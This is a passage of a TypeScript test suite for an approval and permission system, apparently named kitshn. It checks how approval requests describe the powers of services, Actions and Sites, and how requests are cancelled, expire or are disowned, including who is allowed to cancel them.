    return without((await f.view("jo", asked.askId!))!.decision);
  };
  scenario("a service says without a tap what its command can do on another machine", async (f) => {
    nas(f);
    const wipe = {
      on: "place.boot",
      where: { subject: "box" },
      runOn: "denmember",
      handler: { kind: "command", run: "make wipe" },
      recipe: { source: "acme/shop", name: "wipe" },
    };
    const asked = await f.op("bot", "service.apply", {
      cardId: "status",
      command: ["./archive.sh"],
      cwd: "/srv/photos",
      subscriptions: { source: "acme/shop", specs: [wipe] },
    });
    expect(await seenBy(f, asked)).toMatch(/do everything (there|on den)[^]*/);
    expect(
      (await seenBy(f, asked)).split("\n").filter((t) => /den/.test(t) && /everything/.test(t)),
    ).not.toEqual([]);
  });
  scenario("one approver sees without a tap that an Action gets every key", async (f) => {
    nas(f);
    await withKey(f);
    f.unshare();
    f.grant("garden", "bot", { asks: "owner" });
    f.shareWith("bot", { id: "bot-box", targetId: "box", level: "control" });
    f.shareWith("bot", { id: "bot-vault", targetId: "vault", level: "control" });
    const asked = await f.op("bot", "actions.configure", { cardId: "nas", actions: { every, hand } });
    expect(without((await f.op("owner", "ask.read", { askId: asked.askId })).data.decision)).toMatch(
      /every key of vault/,
    );
  });
  scenario("the page says somewhere who can start an Action that also runs by itself", async (f) => {
    nas(f);
    const asked = await f.op("bot", "actions.configure", { cardId: "nas", actions: { every, hook } });
    const { lines, things = [] } = (await f.view("jo", asked.askId!))!.decision as any;
    const page = [
      ...lines.map(({ of, row, text }: any) => (of === undefined ? text : (row ?? text))),
      ...things.map(({ short }: any) => short),
    ];
    expect(page.join("\n")).toContain("Whoever may use the app can start it");
  });
  scenario("a Site says without a tap what goes away and what everybody can read", async (f) => {
    await siteReady(f);
    await f.op("owner", "site.configure", { cardId, active: { collections: { old: {} } } });
    const seen = await seenBy(
      f,
      await site(f, {
        collections: { fresh: { rules: { read: "view", create: "view", update: "view", delete: "view" } } },
        hooks: { one: out("URL") },
      }),
    );
    expect.soft(seen).toContain("Removes the collections: old");
    expect.soft(seen).toContain("Whoever may open the app can delete one");
  });
  scenario("two hooks with two keys name both keys", async (f) => {
    await siteReady(f);
    expect(await seenBy(f, await site(f, { hooks: { one: out("URL"), two: out("URLTWO") } }))).toContain(
      "URLTWO",
    );
  });
  scenario(
    "a Site says without a tap who decides over a check, a call from outside and a press",
    async (f) => {
      await siteReady(f);
      f.shareWith("everyone", { level: "use" });
      f.changed();
      const turnstile = { siteKey: "0xpublic", secretStore: { storeId: "vault", key: "TURN" } };
      const lamp = {
        cardId: "panel",
        op: "site.kv_set",
        fixedInput: { key: "lamp" },
        allowInputKeys: ["value"],
      };
      const seen = await seenBy(
        f,
        await site(f, {
          collections: notes,
          hooks: { contact: out("URL", { turnstile }) },
          inbound: { ci: inbound("CI") },
          ops: { contact: lamp, lamp },
        }),
      );
      expect(seen).toContain(
        'Whoever can change URL, TURN or CI in vault decides where the data of "contact" goes, how the visitors of "contact" are checked and who on the internet can call "ci".',
      );
      expect(seen).toContain('can change the data of panel, and choose "value"');
      // The hook has the name of a button, so no word stands for all of them.
      expect(seen).toContain('can also press "contact" and "lamp" for such a visitor');
    },
  );
  scenario("a second deploy says each power of its Actions once", async (f) => {
    nas(f);
    await withKey(f);
    vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 } as never);
    const workload = { driver: "compose", hostname: "app.example.com" };
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities: { workload } as never }));
    f.changed();
    const act = (run: string, more: object = {}) => ({
      title: run,
      level: "control",
      run: [run],
      secrets: ["vault"],
      ...more,
    });
    const daily = { schedule: "0 3 * * *" };
    const one = { a: act("one", daily), b: act("two") };
    await both(f, (await f.deployApp("a", {}, { actions: one })).askId);
    const { data } = await f.deployApp("a", {}, { actions: one });
    expect(await f.opens(data)).toMatchObject({ ok: true });
    f.report(data.jobId, { kind: "start" });
    const deploy = {
      releaseTag: "r-2",
      previousReleaseTag: null,
      commit: null,
      imageDigest: null,
      strategy: "recreate",
      slot: null,
      retainedReleases: ["r-2"],
    };
    f.report(data.jobId, { kind: "exit", code: 0, signal: null, deploy });
    await expect
      .poll(() => loadGraph(f.sql).cards.get("app" as never)?.capabilities)
      .toHaveProperty("actions");
    const two = { a: act("other", daily), b: act("more", { trigger: "webhook" }) };
    const seen = (await seenBy(f, await f.deployApp("b", { port: 22 }, { actions: two }))).split("\n");
    for (const power of ["can do everything on box", "every key of vault"])
      expect(seen.filter((text) => text.includes(power))).toEqual([expect.stringMatching(/^Both /)]);
    expect(seen.filter((text) => text.includes("address and token of"))).toHaveLength(1);
  });
  scenario("a folded line that changes makes another request", async (f) => {
    await siteReady(f);
    const active = { collections: notes, inbound: { ci: inbound("CI") } };
    const first = await site(f, active);
    expect(first).toMatchObject(asks);
    expect((await site(f, active)).askId).toBe(first.askId);
    // Only a line of a row says who can call it.
    f.shareWith("everyone", { level: "view" });
    f.changed();
    const second = await site(f, active);
    expect(second.askId).not.toBe(first.askId);
    // The name of a card that only a folded line and a short line say.
    const mail = {
      collections: notes,
      hooks: { mail: { target: { kind: "card", cardId: "mailer", path: "/in" } } },
    };
    const third = await site(f, mail);
    putCard(f.sql, { ...(loadGraph(f.sql).cards.get("mailer" as never) as any), name: "somebody else" });
    f.changed();
    expect((await site(f, mail)).askId).not.toBe(third.askId);
    // A limit that only a detail says.
    const more = { ...mail, hooks: { mail: { ...mail.hooks.mail, maxBodyBytes: 2048 } } };
    expect((await site(f, more)).askId).not.toBe(third.askId);
  });
});

describe("a request that somebody takes back is closed for ever", () => {
  /** Everybody approved a command, and its machine is offline. */
  const waiting = async (f: Fixture) => {
    const done = { code: 0, signal: null, stdout: "", stderr: "", truncated: false };
    const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue(done);
    f.sites.offline = false;
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    f.share(TWO, { who: "kim" });
    const { askId } = await f.own("kim", "exec.run", { cardId: "box", argv: ["ls"], detach: true });
    f.sites.offline = true;
    await both(f, askId);
    await expect
      .poll(() => f.view("owner", askId!))
      .toMatchObject({ state: "ready", why: expect.stringMatching("offline") });
    return {
      askId: askId!,
      /** The machine is back, and kitshn tries again. */
      starts: async () => {
        f.sites.offline = false;
        f.advance(60_000);
        await f.settle();
        return sent.mock.calls.length;
      },
    };
  };
  /** Something suspends the request, and then it is as before. */
  const breaks: Record<string, (f: Fixture, inBetween: () => Promise<void>) => Promise<void>> = {
    "a Pause": async (f, inBetween) => {
      f.pause(true);
      await inBetween();
      f.pause(false);
    },
    "a move of its card": async (f, inBetween) => {
      f.sql.exec("UPDATE cards SET room_id='shed' WHERE id='box'");
      await inBetween();
      f.sql.exec("UPDATE cards SET room_id='garden' WHERE id='box'");
    },
    "a share that is away": async (f, inBetween) => {
      f.unshare();
      await inBetween();
      f.share(TWO, { who: "kim" });
    },
  };
  for (const [what, during] of Object.entries(breaks)) {
    for (const who of ["kim", "owner"])
      scenario(`during ${what}, by ${who}`, async (f) => {
        const { askId, starts } = await waiting(f);
        await during(f, async () => {
          expect(await f.op(who, "ask.cancel", { askId })).toMatchObject({ ok: true });
          expect(f.requests()).toEqual(["cancelled"]);
        });
        expect([await starts(), f.requests()]).toEqual([0, ["cancelled"]]);
      });
    scenario(`and without that it starts after ${what}`, async (f) => {
      const { starts } = await waiting(f);
      await during(f, async () => {});
      await starts();
      await expect.poll(starts).toBe(1);
    });
  }

  scenario("while its card is deleted, also after Undo", async (f) => {
    const { askId } = await f.deploy();
    await both(f, askId);
    const { data } = await f.op("owner", "card.delete", { cardId: "site" });
    expect(await f.op("bot", "ask.cancel", { askId })).toMatchObject({ ok: true });
    expect(await f.op("owner", "change.undo", { changeId: data.changeId })).toMatchObject({ ok: true });
    const next = await f.deploy();
    expect(next).toMatchObject(asks);
    expect(next.askId).not.toBe(askId);
    expect(f.requests()).toEqual(expect.arrayContaining(["cancelled", null]));
    expect(await f.op("bot", "ask.cancel", { askId })).toMatchObject({
      error: { message: expect.stringContaining("This request was cancelled.") },
    });
  });

  scenario("and says that it expired when its time was over", async (f) => {
    const { askId } = await f.deploy();
    f.advance(25 * HOUR);
    expect(await f.op("bot", "ask.cancel", { askId })).toMatchObject({
      error: { code: "invalid", message: expect.stringContaining("This request expired.") },
    });
  });

  describe("of a workflow run", () => {
    const cancelled = {
      ok: false,
      error: { code: "refused", message: expect.stringContaining("This request was cancelled.") },
    };
    /** kitshn started the second attempt, and then an owner took the approvals back. */
    const restarted = async (f: Fixture) => {
      const { askId } = await f.run("1");
      await both(f, askId);
      await f.settle();
      expect(f.github.started).toEqual(["1"]);
      expect(await f.op("owner", "ask.cancel", { askId })).toMatchObject({ ok: true });
      return askId;
    };

    byRun("asks nobody again in the attempt that kitshn started", async (f) => {
      await restarted(f);
      for (let i = 0; i < 2; i++) expect(await f.run("1")).toMatchObject(cancelled);
      expect(await f.run("1", { "index.html": "two" })).toMatchObject(cancelled);
      expect(f.requests()).toEqual(["cancelled"]);
      await f.settle();
      expect(f.github.started).toEqual(["1"]);
    });

    byRun("asks as usual in an attempt that a person starts, and in another run", async (f) => {
      const askId = await restarted(f);
      f.github.attempts.set("1", 3);
      const next = await f.run("1");
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(askId);
      expect(await f.run("2")).toMatchObject(asks);
    });

    byRun("leaves what the same attempt does with another app", async (f) => {
      await restarted(f);
      const data = { version: 1, config: {}, grantedBy: null };
      putCard(
        f.sql,
        card("docs", { roomId: "garden", capabilities: { workload: { driver: "site" }, data } }),
      );
      const input = {
        cardId: "docs",
        requestId: "github-1-docs",
        manifest: await manifestOf(FILES, { hostnames: [] }),
      };
      expect(await f.run("1", FILES, { name: "release.deploy", input })).toMatchObject(asks);
    });

    byRun("starts nothing when somebody was faster than the end of the run", async (f) => {
      f.github.running.add("1");
      const { askId } = await f.run("1");
      await both(f, askId);
      await f.settle();
      expect(await f.op("owner", "ask.cancel", { askId })).toMatchObject({ ok: true });
      f.github.running.clear();
      f.advance(60_000);
      await f.settle();
      expect([f.github.started, f.requests()]).toEqual([[], ["cancelled"]]);
    });
  });
});

describe("who may take a request back", () => {
  const cancel = (f: Fixture, askId: string, more: object = {}) =>
    f.as({ memberId: "kim", ...more }, "ask.cancel", { askId });

  scenario("a run of a pull request hears no more of a hidden request than of none", async (f) => {
    const { askId } = await f.deploy();
    expect((await cancel(f, askId!, { preview: true })).error).toEqual({
      code: "not-found",
      message: `No Ask ${askId}.`,
    });
    f.grant("garden", "kim");
    expect((await cancel(f, askId!, { preview: true })).ok).toBe(false);
    expect(f.requests()).toEqual([null]);
  });

  scenario("an owner whose share takes a passkey hears to use it", async (f) => {
    const { askId } = await f.deploy();
    expect((await cancel(f, askId!, { passkey: true })).error?.code).toBe("not-found");
    f.grant("garden", "kim", { needsPasskey: true });
    expect((await cancel(f, askId!)).error).toEqual({
      code: "passkey",
      message: "Confirm with your passkey.",
    });
    expect((await cancel(f, "none")).error?.code).toBe("not-found");
    // A pull request run has no person who could.
    expect((await cancel(f, askId!, { preview: true })).error?.code).toBe("not-found");
    expect(await cancel(f, askId!, { passkey: true })).toMatchObject({ ok: true });
  });

  scenario("whoever asked, also after their sign-ins became one account", async (f) => {
    f.share(TWO, { who: "kim" });
    const { askId } = await f.deploy(FILES, undefined, "kim");
    putMember(f.sql, {
      kind: "leaf",
      id: "kimwork",
      verifier: "person",
      externalId: "w@example.com",
      body: {},
    });
    putMember(f.sql, { id: "kimberly", kind: "identity", body: { name: "Kim" } });
    for (const id of ["kim", "kimwork"]) addMemberEdge(f.sql, "kimberly", id);
    expect((await f.as({ memberId: "kimwork" }, "ask.cancel", { askId })).ok).toBe(false);
    expect(await cancel(f, askId!)).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["cancelled"]);
  });

  scenario("not another person whom an owner gave the same Member later", async (f) => {
    f.share(TWO, { who: "kim" });
    const { askId } = await f.deploy(FILES, undefined, "kim");
    putMember(f.sql, {
      kind: "leaf",
      id: "kim",
      verifier: "person",
      externalId: "sam@example.com",
      body: {},
    });
    expect((await cancel(f, askId!)).error).toEqual({ code: "not-found", message: `No Ask ${askId}.` });
    expect(f.requests()).toEqual([null]);
  });

  byRun("a workflow run takes its own request back", async (f) => {
    const { askId } = await f.run("1");
    const own = await f.run("1", FILES, { name: "ask.cancel", input: { askId } });
    expect(own).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["cancelled"]);
  });

  scenario("whoever asked needs no passkey, and hears how it ended", async (f) => {
    f.share(TWO, { who: "kim" });
    const { askId } = await f.deploy(FILES, undefined, "kim");
    f.grant("garden", "kim", { needsPasskey: true });
    expect(await cancel(f, askId!)).toMatchObject({ ok: true });
    expect((await cancel(f, askId!)).error?.message).toContain("This request was cancelled.");
  });

  scenario("control of one operation, a view, or control that needs others makes no owner", async (f) => {
    const { askId } = await f.deploy();
    for (const share of [{ level: "control", ops: ["release.deploy"] }, { level: "view" }]) {
      f.shareWith("kim", share);
      expect((await cancel(f, askId!)).ok).toBe(false);
    }
    f.sql.exec("DELETE FROM wires WHERE id='to-kim'");
    f.shareAll([{ id: "more", targetId: "garden", who: "kim", requirements: TWO }]);
    expect((await cancel(f, askId!)).ok).toBe(false);
    expect(f.requests()).toEqual([null]);
    f.shareWith("kim", { level: "control" });
    expect(await cancel(f, askId!)).toMatchObject({ ok: true });
  });

  scenario("two at once, and an approval at the same time: one of them ends it", async (f) => {
    const { askId } = await f.deploy();
    await f.approve("jo", askId);
    const row = (await f.view("owner", askId!))!.rows.find((each) => each.actions.includes("approve"))!;
    const response = { requestId: askId, rowId: row.id, nonce: row.nonce, action: "approve" };
    const [first, second] = await Promise.all([
      f.op("bot", "ask.cancel", { askId }),
      f.op("owner", "ask.cancel", { askId }),
      f.identity("owner", "respond", { response }),
    ]);
    expect([first.ok, second.ok].filter(Boolean)).toHaveLength(1);
    expect(f.requests()).toEqual(["cancelled"]);
    const entries = f.sql.exec("SELECT 1 FROM changes WHERE summary LIKE 'request.cancel%'").toArray();
    expect(entries).toHaveLength(1);
  });
});

for (const looked of [false, true])
  scenario(
    `"This wasn't me" during a Pause ends a command that waits (page open before: ${!looked})`,
    async (f) => {
      const done = { code: 0, signal: null, stdout: "", stderr: "", truncated: false };
      const sent = vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue(done);
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      f.share(TWO, { who: "kim" });
      const { askId } = await f.own("kim", "exec.run", { cardId: "box", argv: ["ls"], detach: true });
      f.sites.offline = true;
      await both(f, askId);
      await expect.poll(() => f.view("owner", askId!)).toMatchObject({ state: "ready" });
      f.pause(true);
      if (looked) await f.view("owner", askId!);
      const login = await f.post("kim", "/api/identity/capabilities", JSON.stringify({ version: 1 }));
      const { handle } = await login.json<{ handle: string }>();
      const body = JSON.stringify({ requestId: askId });
      expect((await f.post("kim", "/api/identity/disown", body, { "Kitshn-Login": handle })).status).toBe(
        200,
      );
      f.pause(false);
      f.sites.offline = false;
      for (const later of [60_000, 5 * 60_000]) {
        f.advance(later);
        await f.settle();
      }
      expect(sent).not.toHaveBeenCalled();
      expect(f.requests()).toEqual(["cancelled"]);
      expect(restartOf(f.sql, askId!)?.due).toBeUndefined();
    },
  );

scenario("a call that asks nobody and finds a changed request closes it for good", async (f) => {
  putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
  f.share(TWO, { who: "kim" });
  const login = await f.post("kim", "/api/identity/capabilities", JSON.stringify({ version: 1 }));
  const { handle } = await login.json<{ handle: string }>();
  // Without `f.own`, which reads the Inbox first and closes it there.
  const call = async (more: Record<string, string> = {}) => {
    const headers = { "Kitshn-Login": handle, "Kitshn-Identity": "1", ...more };
    const body = JSON.stringify({ cardId: "box", argv: ["ls"], wait: true });
    return (await f.post("kim", "/op/exec.run", body, headers)).json<Answer>();
  };
  const noAsk = { "X-Kitshn-No-Ask": "1" };
  expect((await call()).askId).toBeTruthy();
  // Nothing changed, so it stays.
  expect((await call(noAsk)).ok).toBe(false);
  expect(f.requests()).toEqual([null]);
  f.share([approval("owner")], { who: "kim" });
  expect((await call(noAsk)).ok).toBe(false);
  expect(f.requests()).toEqual(["stale"]);
});
